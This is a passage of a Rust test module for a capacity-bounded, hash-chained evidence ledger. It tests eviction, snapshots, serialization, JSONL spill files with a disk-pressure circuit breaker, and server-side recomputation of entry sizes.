            assert_eq!(id, EntryId(i));
        }
        assert_eq!(ledger.len(), 5);
        assert_eq!(ledger.total_appended(), 5);
    }

    #[test]
    fn entry_ids_are_monotonic() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        let id1 = ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let id2 = ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        let id3 = ledger
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert!(id1 < id2);
        assert!(id2 < id3);
    }

    // ── Capacity enforcement: max_entries ──

    #[test]
    fn evicts_oldest_when_max_entries_exceeded() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert_eq!(ledger.len(), 3);
        ledger
            .append(make_entry("DEC-004", 4))
            .expect("should succeed");
        assert_eq!(ledger.len(), 3);
        assert_eq!(ledger.total_evicted(), 1);
        let entries: Vec<_> = ledger.iter_all().collect();
        assert_eq!(entries[0].1.decision_id, "DEC-002");
        assert_eq!(entries[2].1.decision_id, "DEC-004");
    }

    #[test]
    fn eviction_is_fifo() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 100_000));
        ledger
            .append(make_entry("DEC-A", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-B", 2))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-C", 3))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-D", 4))
            .expect("should succeed");
        assert_eq!(ledger.len(), 2);
        assert_eq!(ledger.total_evicted(), 2);
        let entries: Vec<_> = ledger.iter_all().collect();
        assert_eq!(entries[0].1.decision_id, "DEC-C");
        assert_eq!(entries[1].1.decision_id, "DEC-D");
    }

    // ── Capacity enforcement: max_bytes ──

    #[test]
    fn evicts_when_max_bytes_exceeded() {
        // bd-o776s: prod charges each chained entry's full serialized size, which now
        // includes the 64-hex prev_entry_hash on every entry after the first and the
        // self-referential size_bytes digits. A naive `estimated_size()*2` budget no longer
        // holds two chained entries, so measure the ACTUAL stored size of the two newest
        // entries and size the budget to exactly that — the third append is then the one
        // that trips the max_bytes eviction.
        let mut probe = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000_000));
        probe
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let after_one = probe.current_bytes();
        probe
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        probe
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        // Bytes of the two newest chained entries (S2 + S3).
        let max_bytes = probe.current_bytes().saturating_sub(after_one);
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, max_bytes));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        assert_eq!(ledger.len(), 2);
        ledger
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert_eq!(ledger.total_evicted(), 1);
        assert!(ledger.current_bytes() <= max_bytes);
    }

    #[test]
    fn rejects_entry_larger_than_max_bytes() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 50));
        let big_entry = make_entry_with_payload("DEC-BIG", 1, 500);
        let result = ledger.append(big_entry);
        assert!(result.is_err());
        assert!(
            matches!(result, Err(LedgerError::EntryTooLarge { .. })),
            "expected EntryTooLarge, got: {result:?}"
        );
    }

    #[test]
    fn max_bytes_enforced_independently_of_max_entries() {
        let small = make_entry("DEC-S", 1);
        let entry_size = small.estimated_size();
        let max_bytes = entry_size * 3;
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(1000, max_bytes));
        for i in 1..=10 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i as u64))
                .expect("should succeed");
        }
        assert!(ledger.current_bytes() <= max_bytes);
        assert!(ledger.len() <= 3);
    }

    // ── iter_recent ──

    #[test]
    fn iter_recent_returns_last_n() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        for i in 1..=5 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        let recent: Vec<_> = ledger.iter_recent(2).collect();
        assert_eq!(recent.len(), 2);
        assert_eq!(recent[0].1.decision_id, "DEC-004");
        assert_eq!(recent[1].1.decision_id, "DEC-005");
    }

    #[test]
    fn iter_recent_with_n_larger_than_entries() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        let recent: Vec<_> = ledger.iter_recent(100).collect();
        assert_eq!(recent.len(), 2);
    }

    #[test]
    fn iter_recent_zero_returns_empty() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let recent: Vec<_> = ledger.iter_recent(0).collect();
        assert_eq!(recent.len(), 0);
    }

    #[test]
    fn iter_recent_on_empty_ledger() {
        let ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        let recent: Vec<_> = ledger.iter_recent(10).collect();
        assert_eq!(recent.len(), 0);
    }

    // ── Snapshot ──

    #[test]
    fn snapshot_is_consistent() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        for i in 1..=3 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        let snap = ledger.snapshot();
        assert_eq!(snap.entries.len(), 3);
        assert_eq!(snap.total_appended, 3);
        assert_eq!(snap.total_evicted, 0);
        assert!(snap.current_bytes > 0);
    }

    #[test]
    fn snapshot_after_eviction() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(2, 100_000));
        for i in 1..=4 {
            ledger
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("should succeed");
        }
        let snap = ledger.snapshot();
        assert_eq!(snap.entries.len(), 2);
        assert_eq!(snap.total_appended, 4);
        assert_eq!(snap.total_evicted, 2);
    }

    #[test]
    fn snapshot_is_cloneable() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let snap1 = ledger.snapshot();
        let snap2 = snap1.clone();
        assert_eq!(snap1.entries.len(), snap2.entries.len());
    }

    // ── Determinism ──

    #[test]
    fn identical_sequences_produce_identical_snapshots() {
        fn run() -> LedgerSnapshot {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
            for i in 1..=5 {
                ledger
                    .append(make_entry(&format!("DEC-{i:03}"), i))
                    .expect("should succeed");
            }
            ledger.snapshot()
        }
        let snap1 = run();
        let snap2 = run();
        assert_eq!(snap1.entries.len(), snap2.entries.len());
        assert_eq!(snap1.total_appended, snap2.total_appended);
        assert_eq!(snap1.total_evicted, snap2.total_evicted);
        for (a, b) in snap1.entries.iter().zip(snap2.entries.iter()) {
            assert_eq!(a.0, b.0);
            assert_eq!(a.1.decision_id, b.1.decision_id);
        }
    }

    #[test]
    fn mr_larger_entry_capacity_preserves_smaller_capacity_suffix() {
        let small = run_sequence(
            LedgerCapacity::new(3, 100_000),
            1,
            8,
            default_verifying_key(),
        )
        .snapshot();
        let large = run_sequence(
            LedgerCapacity::new(5, 100_000),
            1,
            8,
            default_verifying_key(),
        )
        .snapshot();

        let small_ids = snapshot_decision_ids(&small);
        let large_ids = snapshot_decision_ids(&large);
        assert_eq!(small_ids, large_ids[large_ids.len() - small_ids.len()..]);
        assert_eq!(small.total_appended, large.total_appended);
        assert!(small.total_evicted > large.total_evicted);
    }

    #[test]
    fn mr_irrelevant_prefix_noise_preserves_retained_tail() {
        let baseline = run_sequence(
            LedgerCapacity::new(4, 100_000),
            5,
            8,
            default_verifying_key(),
        )
        .snapshot();

        let mut with_prefix = EvidenceLedger::new(LedgerCapacity::new(4, 100_000));
        for i in 1..=8 {
            with_prefix
                .append(make_entry(&format!("DEC-{i:03}"), i))
                .expect("append with prefix noise should succeed");
        }
        let noisy = with_prefix.snapshot();

        assert_eq!(
            snapshot_decision_ids(&baseline),
            snapshot_decision_ids(&noisy)
        );
        assert_eq!(baseline.total_appended + 4, noisy.total_appended);
        assert_eq!(baseline.total_evicted + 4, noisy.total_evicted);
    }

    #[test]
    fn mr_iter_recent_is_suffix_of_all_entries_for_each_window() {
        let ledger = run_sequence(
            LedgerCapacity::new(6, 100_000),
            1,
            6,
            default_verifying_key(),
        );
        let all_ids = iter_decision_ids(&ledger);

        for window in [0, 1, 3, 6, 10] {
            let recent_ids: Vec<_> = ledger
                .iter_recent(window)
                .map(|(_, entry, _)| entry.decision_id.clone())
                .collect();
            let expected_len = window.min(all_ids.len());
            assert_eq!(recent_ids, all_ids[all_ids.len() - expected_len..]);
        }
    }

    #[test]
    fn mr_rejected_entry_does_not_mutate_snapshot_or_counters() {
        let mut ledger = run_sequence(
            LedgerCapacity::new(3, 100_000),
            1,
            3,
            default_verifying_key(),
        );
        let before = ledger.snapshot();

        let too_large = make_entry_with_payload("DEC-TOO-LARGE", 99, 200_000);
        let result = ledger.append(too_large);

        assert!(matches!(result, Err(LedgerError::EntryTooLarge { .. })));
        let after = ledger.snapshot();
        assert_eq!(
            snapshot_decision_ids(&before),
            snapshot_decision_ids(&after)
        );
        assert_eq!(before.total_appended, after.total_appended);
        assert_eq!(before.total_evicted, after.total_evicted);
        assert_eq!(before.current_bytes, after.current_bytes);
    }

    #[test]
    fn mr_entry_count_capacity_and_byte_capacity_retain_same_uniform_suffix() {
        // bd-o776s: each signed, chained entry now carries a 128-hex signature and a 64-hex
        // prev_entry_hash that `estimated_size()` omits, so a naive `estimated_size()*3`
        // budget can no longer hold three entries. Size the byte budget from the ACTUAL
        // steady-state size of three chained entries (measured via a count-capacity probe)
        // so the byte-capacity ledger retains the same 3-entry suffix as the count cap.
        let three_entry_bytes = run_sequence(
            LedgerCapacity::new(3, 1_000_000),
            1,
            9,
            default_verifying_key(),
        )
        .snapshot()
        .current_bytes;
        let by_count = run_sequence(
            LedgerCapacity::new(3, 1_000_000),
            1,
            9,
            default_verifying_key(),
        )
        .snapshot();
        let by_bytes = run_sequence(
            LedgerCapacity::new(100, three_entry_bytes),
            1,
            9,
            default_verifying_key(),
        )
        .snapshot();

        assert_eq!(
            snapshot_decision_ids(&by_count),
            snapshot_decision_ids(&by_bytes)
        );
        assert_eq!(by_count.total_appended, by_bytes.total_appended);
        assert_eq!(by_count.total_evicted, by_bytes.total_evicted);
        assert!(by_bytes.current_bytes <= three_entry_bytes);
    }

    #[test]
    fn mr_plain_and_lab_spill_ledgers_retain_same_snapshot() {
        let mut plain = EvidenceLedger::new(LedgerCapacity::new(3, 100_000));
        let mut spill =
            LabSpillMode::new(LedgerCapacity::new(3, 100_000), Box::new(Vec::<u8>::new()));

        for i in 1..=6 {
            let entry = make_entry(&format!("DEC-{i:03}"), i);
            plain
                .append(entry.clone())
                .expect("plain append should succeed");
            spill.append(entry).expect("spill append should succeed");
        }

        let plain_snapshot = plain.snapshot();
        let spill_snapshot = spill.snapshot();
        assert_eq!(
            snapshot_decision_ids(&plain_snapshot),
            snapshot_decision_ids(&spill_snapshot)
        );
        assert_eq!(plain_snapshot.total_appended, spill_snapshot.total_appended);
        assert_eq!(plain_snapshot.total_evicted, spill_snapshot.total_evicted);
        assert_eq!(plain_snapshot.current_bytes, spill_snapshot.current_bytes);
    }

    #[test]
    fn mr_shared_and_plain_ledgers_match_for_same_sequential_inputs() {
        let mut plain = EvidenceLedger::new(LedgerCapacity::new(4, 100_000));
        let shared = SharedEvidenceLedger::new(LedgerCapacity::new(4, 100_000));

        for i in 1..=7 {
            let entry = make_entry(&format!("DEC-{i:03}"), i);
            plain
                .append(entry.clone())
                .expect("plain append should succeed");
            shared.append(entry).expect("shared append should succeed");
        }

        let plain_snapshot = plain.snapshot();
        let shared_snapshot = shared.snapshot();
        assert_eq!(
            snapshot_decision_ids(&plain_snapshot),
            snapshot_decision_ids(&shared_snapshot)
        );
        assert_eq!(
            plain_snapshot.total_appended,
            shared_snapshot.total_appended
        );
        assert_eq!(plain_snapshot.total_evicted, shared_snapshot.total_evicted);
    }

    #[test]
    fn mr_snapshot_clone_is_unchanged_by_append_transform() {
        let mut ledger = run_sequence(
            LedgerCapacity::new(4, 100_000),
            1,
            4,
            default_verifying_key(),
        );
        let before = ledger.snapshot();

        ledger
            .append(make_entry("DEC-005", 5))
            .expect("append after snapshot should succeed");

        let after = ledger.snapshot();
        assert_eq!(
            snapshot_decision_ids(&before),
            vec!["DEC-001", "DEC-002", "DEC-003", "DEC-004"]
        );
        assert_eq!(
            snapshot_decision_ids(&after),
            vec!["DEC-002", "DEC-003", "DEC-004", "DEC-005"]
        );
        assert_eq!(before.total_appended + 1, after.total_appended);
        assert_eq!(before.total_evicted + 1, after.total_evicted);
    }

    #[test]
    fn mr_timestamp_derivation_saturates_at_epoch_overflow_boundary() {
        let safe = test_entry("DEC-SAFE", u64::MAX / 1000);
        assert_eq!(safe.timestamp_ms, (u64::MAX / 1000) * 1000);

        let overflow = test_entry("DEC-OVERFLOW", (u64::MAX / 1000) + 1);
        assert_eq!(overflow.timestamp_ms, u64::MAX);

        let max = test_entry("DEC-MAX", u64::MAX);
        assert_eq!(max.timestamp_ms, u64::MAX);
    }

    // ── Serialization ──

    #[test]
    fn evidence_entry_serialization_roundtrip() {
        let entry = make_entry("DEC-001", 42);
        let json = serde_json::to_string(&entry).expect("should succeed");
        let parsed: EvidenceEntry = serde_json::from_str(&json).expect("should succeed");
        assert_eq!(entry, parsed);
    }

    #[test]
    fn snapshot_serialization_roundtrip() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let snap = ledger.snapshot();
        let json = serde_json::to_string(&snap).expect("should succeed");
        let parsed: LedgerSnapshot = serde_json::from_str(&json).expect("should succeed");
        assert_eq!(snap.entries.len(), parsed.entries.len());
    }

    // ── Display ──

    #[test]
    fn entry_id_display() {
        assert_eq!(format!("{}", EntryId(1)), "E-00000001");
        assert_eq!(format!("{}", EntryId(42)), "E-00000042");
    }

    #[test]
    fn ledger_error_display() {
        let err = LedgerError::EntryTooLarge {
            entry_size: 1000,
            max_bytes: 500,
        };
        assert!(err.to_string().contains("1000"));
        assert!(err.to_string().contains("500"));
    }

    // ── Lab spill mode ──

    #[test]
    fn lab_spill_writes_jsonl() {
        let buffer: Vec<u8> = Vec::new();
        let mut spill = LabSpillMode::new(LedgerCapacity::new(100, 100_000), Box::new(buffer));
        spill
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        spill
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        assert_eq!(spill.len(), 2);
    }

    #[test]
    fn spill_writer_streams_jsonl_without_string_buffer() {
        let (writer, buffer) = SharedBufferWriter::new();
        let mut spill_writer = SpillWriter::Generic(Box::new(writer));
        let entry = make_entry("DEC-SPILL-STREAM", 9);

        let json_bytes = spill_writer
            .append_json_entry(&entry)
            .expect("spill writer should serialize directly");

        let captured = captured_text(&buffer);
        let line = captured
            .strip_suffix('\n')
            .expect("spill output should end with newline");
        let expected_line =
            serde_json::to_string(&entry).expect("entry serialization should succeed");

        assert_eq!(json_bytes, expected_line.len());
        assert_eq!(line, expected_line);
    }

    #[test]
    fn spill_writer_generic_defers_flush_until_sync() {
        let (writer, buffer, flush_count) = FlushCountingWriter::new();
        let mut spill_writer = SpillWriter::Generic(Box::new(writer));
        let entry = make_entry("DEC-SPILL-FLUSH", 10);

        spill_writer
            .append_json_entry(&entry)
            .expect("generic spill writer should buffer between appends");

        let captured = captured_text(&buffer);
        let line = captured
            .strip_suffix('\n')
            .expect("spill output should end with newline");
        let expected_line =
            serde_json::to_string(&entry).expect("entry serialization should succeed");

        assert_eq!(line, expected_line);
        assert_eq!(flush_count.load(Ordering::SeqCst), 0);

        spill_writer
            .sync_durability()
            .expect("explicit sync should flush generic writer");
        assert_eq!(flush_count.load(Ordering::SeqCst), 1);
    }

    #[test]
    fn spill_writer_file_buffers_jsonl_without_changing_bytes() {
        let dir = tempfile::tempdir().expect("should succeed");
        let spill_path = dir.path().join("buffered_spill.jsonl");
        let file = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&spill_path)
            .expect("spill file should open");
        let mut spill_writer = SpillWriter::File(new_spill_file_writer(file));
        let entry = make_entry("DEC-SPILL-FILE", 11);

        let json_bytes = spill_writer
            .append_json_entry(&entry)
            .expect("spill writer should serialize directly");
        spill_writer
            .sync_durability()
            .expect("buffered file writer should flush and sync");
        drop(spill_writer);

        let captured = std::fs::read_to_string(&spill_path).expect("spill file should be readable");
        let line = captured
            .strip_suffix('\n')
            .expect("spill output should end with newline");
        let expected_line =
            serde_json::to_string(&entry).expect("entry serialization should succeed");

        assert_eq!(json_bytes, expected_line.len());
        assert_eq!(line, expected_line);
    }

    #[test]
    fn lab_spill_file_uses_large_buffer_capacity() {
        let dir = tempfile::tempdir().expect("should succeed");
        let spill_path = dir.path().join("spill-capacity.jsonl");
        let spill = LabSpillMode::with_file(LedgerCapacity::new(4, 4096), &spill_path)
            .expect("spill file should open");

        match spill.spill_writer {
            SpillWriter::File(file) => assert_eq!(file.capacity(), SPILL_FILE_BUFFER_BYTES),
            SpillWriter::Generic(_) => {
                assert!(false, "with_file should use a file-backed spill writer")
            }
        }
    }

    #[test]
    fn disk_usage_matches_filesystem_space_provider() {
        let dir = tempfile::tempdir().expect("should succeed");
        let total = fs2::total_space(dir.path()).expect("total space should be readable");
        let available =
            fs2::available_space(dir.path()).expect("available space should be readable");
        assert!(
            total > 0,
            "test filesystem should report nonzero total space"
        );

        let expected = total.saturating_sub(available.min(total)) as f64 / total as f64;
        let observed = get_disk_usage(dir.path()).expect("disk usage should be readable");

        // The filesystem is live: concurrent writers move `available` between
        // the two reads, so exact equality only holds on an idle disk.
        assert!(
            (observed - expected).abs() < 0.01,
            "disk usage should track the space provider: observed={observed} expected={expected}"
        );
        assert!((0.0..=1.0).contains(&observed));
    }

    #[test]
    fn lab_spill_file_zero_threshold_opens_circuit_before_spill_write() {
        let dir = tempfile::tempdir().expect("should succeed");
        let spill_path = dir.path().join("spill-circuit-breaker.jsonl");
        let mut spill = LabSpillMode::with_file(LedgerCapacity::new(4, 4096), &spill_path)
            .expect("spill file should open");

        spill
            .set_disk_threshold(0.0)
            .expect("zero threshold should be accepted");
        let id = spill
            .append(make_entry("DEC-SPILL-CIRCUIT", 17))
            .expect("memory append should continue when spill circuit is open");
        let status = spill.circuit_breaker_status();

        assert_eq!(id, EntryId(1));
        assert!(status.is_open);
        assert!(!status.emergency_halt);
        assert!(status.disk_usage.is_some());
        assert_eq!(spill.len(), 1);

        spill
            .sync_evidence_durability()
            .expect("sync should succeed with no file spill writes");
        drop(spill);

        let content = std::fs::read_to_string(&spill_path).expect("spill file should be readable");
        assert!(
            content.is_empty(),
            "open circuit breaker should skip JSONL spill writes"
        );
    }

    #[test]
    fn lab_spill_to_tempfile() {
        let dir = tempfile::tempdir().expect("should succeed");
        let spill_path = dir.path().join("evidence_spill.jsonl");
        {
            let mut spill = LabSpillMode::with_file(LedgerCapacity::new(100, 100_000), &spill_path)
                .expect("should succeed");
            // bd-o776s: pin the disk-pressure circuit breaker threshold to 1.0 so this
            // spill-write test is independent of host disk fullness. The default 0.95
            // threshold opens the breaker (skipping JSONL spill writes) on a >95%-full
            // host, which is environment-dependent — not what this test exercises.
            spill
                .set_disk_threshold(1.0)
                .expect("threshold pin should be accepted");
            spill
                .append(make_entry("DEC-001", 1))
                .expect("should succeed");
            spill
                .append(make_entry("DEC-002", 2))
                .expect("should succeed");
            spill
                .append(make_entry("DEC-003", 3))
                .expect("should succeed");
        }
        let content = std::fs::read_to_string(&spill_path).expect("should succeed");
        let lines: Vec<&str> = content.lines().collect();
        assert_eq!(lines.len(), 3);
        for line in &lines {
            let parsed: EvidenceEntry = serde_json::from_str(line).expect("should succeed");
            assert_eq!(parsed.schema_version, "1.0");
        }
    }

    #[test]
    fn lab_spill_with_file_persists_acknowledged_entry_after_forced_drop() {
        let dir = tempfile::tempdir().expect("should succeed");
        let spill_path = dir.path().join("durable_evidence_spill.jsonl");

        let acknowledged_id = {
            let mut spill = LabSpillMode::with_file(LedgerCapacity::new(100, 100_000), &spill_path)
                .expect("spill file should open");
            // bd-o776s: pin the disk-pressure circuit breaker threshold to 1.0 so this
            // durability test is independent of host disk fullness. The default 0.95
            // threshold opens the breaker (skipping the spill write) on a >95%-full host.
            spill
                .set_disk_threshold(1.0)
                .expect("threshold pin should be accepted");
            let id = spill
                .append(make_entry("DEC-DURABLE", 7))
                .expect("file-backed spill append should acknowledge buffered write");
            assert_eq!(spill.len(), 1);
            drop(spill);
            id
        };

        let content = std::fs::read_to_string(&spill_path).expect("synced spill file should exist");
        let lines: Vec<&str> = content.lines().collect();
        assert_eq!(acknowledged_id, EntryId(1));
        assert_eq!(lines.len(), 1);

        let parsed: EvidenceEntry =
            serde_json::from_str(lines[0]).expect("spill line should parse");
        assert_eq!(parsed.decision_id, "DEC-DURABLE");
        assert_eq!(parsed.epoch_id, 7);
    }

    #[test]
    fn appended_entries_use_final_serialized_size_after_hash_chain_finalization() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("first append");
        ledger
            .append(make_entry("DEC-002", 2))
            .expect("second append");

        let snapshot = ledger.snapshot();
        let serialized_total: usize = snapshot
            .entries
            .iter()
            .map(|(_, entry)| {
                serde_json::to_string(entry)
                    .expect("entry serialization")
                    .len()
            })
            .sum();
        let second_entry = &snapshot.entries[1].1;

        assert!(
            !second_entry.prev_entry_hash.is_empty(),
            "hash-chained entries must carry the prior hash"
        );
        assert_eq!(
            second_entry.size_bytes,
            serde_json::to_string(second_entry)
                .expect("entry serialization")
                .len(),
            "size_bytes must reflect the finalized entry including prev_entry_hash"
        );
        assert_eq!(
            ledger.current_bytes(),
            serialized_total,
            "ledger byte accounting must match the finalized retained entries"
        );
    }

    #[test]
    fn append_normalizes_client_size_bytes_without_changing_hash_chain_validation() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("first append");

        let expected_prev_hash = ledger
            .last_entry_hash
            .as_ref()
            .map(encode_entry_hash)
            .expect("first append should establish chain hash");
        let mut second_entry = make_entry("DEC-002", 2);
        second_entry.size_bytes = usize::MAX;
        second_entry.prev_entry_hash = expected_prev_hash.clone();

        ledger.append(second_entry).expect("second append");

        let snapshot = ledger.snapshot();
        let appended_entry = &snapshot.entries[1].1;
        assert!(
            appended_entry.size_bytes < usize::MAX,
            "ledger must recompute server-owned size_bytes"
        );
        assert!(
            !appended_entry.prev_entry_hash.is_empty(),
            "hash chain linkage must still be finalized"
        );
        assert_eq!(
            appended_entry.prev_entry_hash, expected_prev_hash,
            "external prev_entry_hash contract must stay hex-encoded even if the ledger stores raw hash bytes internally"
        );
    }

    #[test]
    fn validate_append_finalizes_owned_entry_without_losing_payload() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000));
        ledger
            .append(make_entry("DEC-001", 1))
            .expect("first append");

        let expected_prev_hash = ledger
            .last_entry_hash
            .as_ref()
            .map(encode_entry_hash)
            .expect("first append should establish chain hash");
        let mut entry = make_entry("DEC-002", 2);
        entry.prev_entry_hash = expected_prev_hash.clone();
        entry.payload = serde_json::json!({
            "padding": "x".repeat(64),
            "nested": { "epoch": 2, "decision": "DEC-002" }
        });
        let expected_payload = entry.payload.clone();

        let (normalized_entry, _entry_size, precomputed_hash, replay_signature) = ledger
            .validate_append(entry)
            .expect("validation should succeed");

        assert!(replay_signature.is_none());
        assert_eq!(normalized_entry.prev_entry_hash, expected_prev_hash);
        assert_eq!(normalized_entry.payload, expected_payload);
        assert_eq!(
            precomputed_hash,
            ledger.compute_entry_hash(&normalized_entry)
        );
    }

    #[test]
    fn server_computed_size_matches_serialized_length_across_digit_boundary() {
        let mut found_digit_boundary = false;

        for payload_size in 0..4096 {
            let mut entry = test_entry("DEC-BOUNDARY", 1);
            entry.payload = serde_json::json!({ "padding": "x".repeat(payload_size) });

            let mut zero_sized = entry.clone();
            zero_sized.size_bytes = 0;
            let base_size = serialized_entry_size(&zero_sized);

            let (normalized, computed_size) = entry_with_server_computed_size(entry);
            let serialized_len = serde_json::to_string(&normalized)
                .expect("normalized entry serialization")
                .len();

            assert_eq!(
                computed_size, serialized_len,
                "closed-form size solver must match actual serialized length"
            );

            // bd-o776s: a size_bytes decimal-boundary crossover is when the real serialized
            // length (which carries the self-referential size_bytes digits) lands in a
            // different digit bucket than the naive base estimate (which serializes size_bytes
            // as the single char "0"). Compare against `base_size` itself: this fires at e.g.
            // base_size = 999 → computed = 1002, exercising the solver's fixed-point iteration.
            // (The prior comparison against `initial_guess` already absorbed that one bump, so
            // it never fired as the entry base size drifted.)
            if decimal_digit_count(computed_size) != decimal_digit_count(base_size) {
                found_digit_boundary = true;
                break;
            }
        }

        assert!(
            found_digit_boundary,
            "test should exercise a size_bytes decimal-boundary crossover"
        );
    }

    #[test]
    fn estimated_size_matches_serialized_utf8_length() {
        let mut entry = test_entry("DEC-UTF8", 1);
        entry.payload = serde_json::json!({
            "message": "trust-native runtime",
            "unicode": "🙂漢字"
        });

        assert_eq!(
            entry.estimated_size(),
            serde_json::to_string(&entry)
                .expect("entry serialization")
                .len(),
            "estimated_size must track exact serialized UTF-8 byte length"
        );
    }

    #[test]
    fn entry_hash_changes_when_unsigned_decision_metadata_changes() {
        let ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000));
        let base_entry = make_entry("DEC-001", 1);

        let mut different_kind = base_entry.clone();
        different_kind.decision_kind = DecisionKind::Deny;

        let mut different_time = base_entry.clone();
        different_time.decision_time = "2026-01-01T00:00:01Z".to_string();

        assert_ne!(
            ledger.compute_entry_hash(&base_entry),
            ledger.compute_entry_hash(&different_kind),
            "hash chain must distinguish decision kind changes even without signatures"
        );
        assert_ne!(
            ledger.compute_entry_hash(&base_entry),
            ledger.compute_entry_hash(&different_time),
            "hash chain must distinguish decision timestamp changes even without signatures"
        );
    }

    #[test]
    fn public_evidence_entry_hash_hex_matches_internal_chain_hash() {
        let ledger = EvidenceLedger::new(LedgerCapacity::new(10, 100_000));
        let entry = make_entry("DEC-001", 1);

        assert_eq!(
            evidence_entry_hash_hex(&entry),
            encode_entry_hash(&ledger.compute_entry_hash(&entry)),
            "public hash-chain helper must match the ledger's internal chain digest"
        );
    }

    #[test]
    fn lab_spill_eviction_still_works() {
        let buffer: Vec<u8> = Vec::new();
        let mut spill = LabSpillMode::new(LedgerCapacity::new(2, 100_000), Box::new(buffer));
        spill
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        spill
            .append(make_entry("DEC-002", 2))
            .expect("should succeed");
        spill
            .append(make_entry("DEC-003", 3))
            .expect("should succeed");
        assert_eq!(spill.len(), 2);
        assert_eq!(spill.ledger().total_evicted(), 1);
    }

    #[test]
    fn lab_spill_snapshot() {
        let buffer: Vec<u8> = Vec::new();
        let mut spill = LabSpillMode::new(LedgerCapacity::new(100, 100_000), Box::new(buffer));
        spill
            .append(make_entry("DEC-001", 1))
            .expect("should succeed");
        let snap = spill.snapshot();
        assert_eq!(snap.entries.len(), 1);
    }

    #[test]
    fn zero_entry_capacity_rejects_append() {
        let mut ledger = EvidenceLedger::new(LedgerCapacity::new(0, 100_000));

        let result = ledger.append(make_entry("DEC-001", 1));

        assert!(matches!(result, Err(LedgerError::ZeroEntryCapacity)));
        assert!(ledger.is_empty());
        assert_eq!(ledger.total_appended(), 0);
    }

    #[test]
    fn lab_spill_write_failure_does_not_mutate_ledger() {
        let mut spill = LabSpillMode::new(
            LedgerCapacity::new(100, 100_000),
            Box::new(FailingWriteWriter),
        );

        let result = spill.append(make_entry("DEC-001", 1));

        assert!(matches!(result, Err(LedgerError::SpillError { .. })));
        assert_eq!(spill.len(), 0);
        assert!(spill.is_empty());
        assert_eq!(spill.snapshot().total_appended, 0);
    }

    #[test]
    fn lab_spill_sync_flush_failure_preserves_buffered_entry() {
        let mut spill = LabSpillMode::new(
            LedgerCapacity::new(100, 100_000),
            Box::new(FailingFlushWriter),
        );

        let id = spill
            .append(make_entry("DEC-001", 1))
            .expect("append should stay buffered until sync");
        assert_eq!(id, EntryId(1));
        assert_eq!(spill.len(), 1);
        assert!(!spill.is_empty());
        assert_eq!(spill.snapshot().total_appended, 1);

        let result = spill.sync_evidence_durability();
        assert!(matches!(result, Err(LedgerError::SpillError { .. })));
        assert_eq!(spill.len(), 1);
        assert_eq!(spill.snapshot().total_appended, 1);
    }

    #[test]
    fn lab_spill_oversized_entry_rejected_before_writer_use() {
        let mut spill =
            LabSpillMode::new(LedgerCapacity::new(100, 50), Box::new(PanicOnWriteWriter));

        let result = spill.append(make_entry_with_payload("DEC-BIG", 1, 500));

        assert!(matches!(result, Err(LedgerError::EntryTooLarge { .. })));
        assert_eq!(spill.len(), 0);
        assert_eq!(spill.snapshot().total_appended, 0);
    }

    #[test]
    fn lab_spill_zero_entry_capacity_rejected_before_writer_use() {
        let mut spill = LabSpillMode::new(
            LedgerCapacity::new(0, 100_000),
            Box::new(PanicOnWriteWriter),
        );

        let result = spill.append(make_entry("DEC-001", 1));

        assert!(matches!(result, Err(LedgerError::ZeroEntryCapacity)));
        assert!(spill.is_empty());
